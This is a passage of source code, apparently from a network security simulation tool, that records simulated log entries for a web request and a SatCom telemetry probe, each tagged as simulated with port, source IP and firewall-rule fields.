      return this.recordLog({ service: "WEB", port: 3000, sourceIp: targetIp, action: `Simulated HTTP request ${command}`, payload: `SIMULATED GET ${command}`, blocked: false, source: "SIMULATION", executionStatus: "SIMULATED", firewallRule: rule.commandExecuted, severity: "WARN" });
    }
    const rule = simulatedRule("ip-route", "Simulated SatCom telemetry probe");
    return this.recordLog({ service: "SATCOM", port: 2323, sourceIp: targetIp, action: "Simulated SatCom telemetry probe", command, payload: "SIMULATED SatCom event", blocked: false, source: "SIMULATION", executionStatus: "SIMULATED", firewallRule: rule.commandExecuted, severity: "WARN" });
  }
}
